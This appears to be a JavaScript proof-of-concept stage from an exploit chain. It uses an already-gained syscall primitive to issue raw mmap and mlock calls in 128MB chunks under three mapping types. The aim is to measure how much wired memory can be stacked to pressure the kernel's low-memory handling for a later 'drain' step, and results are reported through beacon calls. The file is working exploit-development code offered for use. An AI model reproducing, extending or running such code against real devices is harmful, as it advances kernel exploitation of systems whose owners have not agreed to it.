// Exotic pressure headroom: can we consume MORE than the 1.15GB MAP_PRIVATE|ANON ceiling via other
// allocation types (separate budgets)? Each phase mmaps 128MB chunks + mlock (wire=physical) until failure.
//   A: MAP_PRIVATE|ANON (0x1002)  -- the known ~1.15GB flexible-memory budget
//   B: MAP_SHARED|ANON  (0x1001)  -- shared anon; may be a separate pool
//   C: /dev/zero MAP_SHARED       -- file-backed shared; may be a separate pool
// If B/C add chunks AFTER A is exhausted, we have more total pressure to stack against vm_lowmem.
// Beacons: MC2.

const SYS_MMAP = 0x1dd, SYS_MLOCK = 0xcb, SYS_OPEN = 0x5;
const MC_NOFD = 0xffffffffffffffffn;
const CH = 0x8000000n;        // 128 MB
const CHMB = 128;
const NA = 12, NB = 12, NC = 10;

function m2_sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }

let m2 = null;

function poc_run() {
  const path = alloc_string('/dev/zero');
  const calls = []; const push = (c) => { calls.push(c); return calls.length - 1; };

  const zopen = m2_sc(SYS_OPEN, [path, 0, 0]); zopen.socket = true; const i_zopen = push(zopen);

  const phase = (flags, fdTag, n) => {
    const idx = [];
    for (let i = 0; i < n; i++) {
      // mmap(0, CH, RW, flags, fd, 0); for /dev/zero fd comes from zopen via .fd
      const mm = m2_sc(SYS_MMAP, [0, CH, 3, flags, fdTag ? 0 : MC_NOFD, 0]);
      if (fdTag) mm.fd = true;                       // arg0 overwritten by zopen fd -> but mmap arg0 is addr!
      const ml = m2_sc(SYS_MLOCK, [0, CH]);
      mm.forward = [{ to: ml, arg: 0 }];
      idx.push({ mm: push(mm), ml: push(ml) });
    }
    return idx;
  };

  // NOTE: for /dev/zero we need fd in arg4, not arg0. .fd forwarding only hits arg0, so handle C via forward.
  const A = phase(0x1002, false, NA);                // MAP_PRIVATE|ANON
  const B = phase(0x1001, false, NB);                // MAP_SHARED|ANON
  // C: /dev/zero MAP_SHARED(0x1) -> fd in arg4; forward zopen fd into each mmap arg4
  const C = [];
  for (let i = 0; i < NC; i++) {
    const mm = m2_sc(SYS_MMAP, [0, CH, 3, 0x1, 0, 0]);
    const ml = m2_sc(SYS_MLOCK, [0, CH]);
    mm.forward = [{ to: ml, arg: 0 }];
    zopen.forward = zopen.forward || [];
    zopen.forward.push({ to: mm, arg: 4 });          // zopen fd -> mmap arg4 (fd)
    C.push({ mm: push(mm), ml: push(ml) });
  }

  m2 = { i_zopen, A, B, C };
  return calls;
}

function m2_i32(slot) { return stage_view.getInt32(RESULT_OFF + slot * 8, true); }
function m2_u64(slot) { return stage_view.getBigUint64(RESULT_OFF + slot * 8, true); }

function count(arr) {
  let ok = 0, first_fail = -1;
  for (let i = 0; i < arr.length; i++) {
    const addr = m2_u64(arr[i].mm + 1);              // slot = idx+1
    const ml = m2_i32(arr[i].ml + 1);
    const good = !(addr > 0xffffffffffff0000n) && ml === 0;
    if (good) ok++; else if (first_fail < 0) first_fail = i;
  }
  return { ok, first_fail };
}

function poc_main() {
  if (!m2) { beacon('MC2', 'state missing'); flush_beacons(); return; }
  const zfd = m2_i32(m2.i_zopen + 1);
  const a = count(m2.A), b = count(m2.B), c = count(m2.C);
  beacon('MC2', `zfd=${zfd} | A(priv anon)=${a.ok}*${CHMB}=${a.ok * CHMB}MB | B(shared anon)=${b.ok}*${CHMB}=${b.ok * CHMB}MB | C(/dev/zero)=${c.ok}*${CHMB}=${c.ok * CHMB}MB`);
  flush_beacons();
  const total = (a.ok + b.ok + c.ok) * CHMB;
  beacon('MC2', `VERDICT total wired = ${total}MB. ${total > 1500 ? 'EXOTIC STACKING WORKS -> more pressure available for S1 drain' : 'no extra budget beyond ~1.15GB; all types share the flexible-memory pool'}`);
  flush_beacons();
}
